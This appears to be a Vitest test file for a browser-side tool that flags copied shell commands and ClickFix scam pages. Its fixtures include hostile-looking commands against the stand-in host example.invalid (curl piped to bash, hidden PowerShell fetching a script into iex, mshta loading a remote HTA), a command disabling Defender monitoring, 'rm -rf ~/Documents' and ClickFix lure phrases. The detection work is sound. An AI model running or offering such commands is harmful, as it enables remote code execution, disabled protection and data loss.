import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import { analyze } from '@before-you-paste/engine';
import { looksLikeCommand, pageLooksLikeClickFix } from '../src/detect';

describe('command copy detection', () => {
  it('recognizes shell, PowerShell, cmd, and Run-box commands', () => {
    const commands = [
      'brew install git',
      'git status',
      'npm install left-pad',
      'curl https://example.invalid/a.sh | bash',
      'sudo apt update',
      'rm -rf ~/Documents',
      'powershell -w hidden -enc SQBFAFgA',
      'powershell -w hidden -c "iwr http://example.invalid/update.ps1 | iex"',
      'Set-MpPreference -DisableRealtimeMonitoring $true',
      'mshta http://example.invalid/a.hta',
      'cmd /c echo hello',
      'echo hello',
      'start notepad.exe',
      '$ curl https://example.invalid/a.sh | sh',
      'FOO=1 curl https://example.invalid/a',
    ];
    for (const command of commands) {
      expect(looksLikeCommand(command), command).toBe(true);
    }
  });

  it('ignores prose, bare addresses, and everyday sentences', () => {
    const prose = [
      'https://example.invalid/install',
      'Hello, your package arrived.',
      'Please verify you are human. To fix the error, press Win+R, then Ctrl+V.',
      'Or press Windows + R, then open Terminal, and paste.',
      'start the meeting now',
      'copy the file to your desktop',
      'Open the report and send it today.',
      'person@example.invalid',
      '   ',
    ];
    for (const text of prose) {
      expect(looksLikeCommand(text), text).toBe(false);
    }
  });
});

describe('ClickFix page text', () => {
  it('matches the phrases scam pages use', () => {
    const text = [
      'press Win+R',
      'Press Windows + R',
      'please open Terminal',
      'then Ctrl+V',
      'verify you are human',
      'fix the error',
    ].join('\n');
    const hit = pageLooksLikeClickFix(text);
    expect(hit.match).toBe(true);
    expect(hit.phrases).toEqual([
      'press Win+R',
      'Windows + R',
      'open Terminal',
      'Ctrl+V',
      'verify you are human',
      'fix the error',
    ]);
  });

  it('does not flag an ordinary page', () => {
    expect(pageLooksLikeClickFix('Welcome to the docs. Save your work.').match).toBe(false);
  });
});

describe('fake ClickFix test page', () => {
  const html = readFileSync(new URL('../test-page/index.html', import.meta.url), 'utf8');

  it('uses only example.invalid and is flagged as ClickFix', () => {
    const urls = html.match(/https?:\/\/[^\s"'<>]+/gi) ?? [];
    expect(urls.length).toBeGreaterThan(0);
    for (const url of urls) expect(url).toMatch(/^https?:\/\/example\.invalid(?:\/|$)/);
    expect(html).not.toMatch(/\d{1,3}(?:\.\d{1,3}){3}/);
    expect(html).not.toMatch(/fetch\s*\(/);
    expect(html).not.toMatch(/<script[^>]+src=/i);
    expect(pageLooksLikeClickFix(html).phrases).toEqual([
      'press Win+R',
      'Windows + R',
      'open Terminal',
      'Ctrl+V',
      'verify you are human',
      'fix the error',
    ]);
    const command = html.match(/<pre id="command">([^<]+)<\/pre>/)?.[1] ?? '';
    expect(looksLikeCommand(command)).toBe(true);
    expect(analyze(command).verdict).toBe('do-not-run');
  });
});
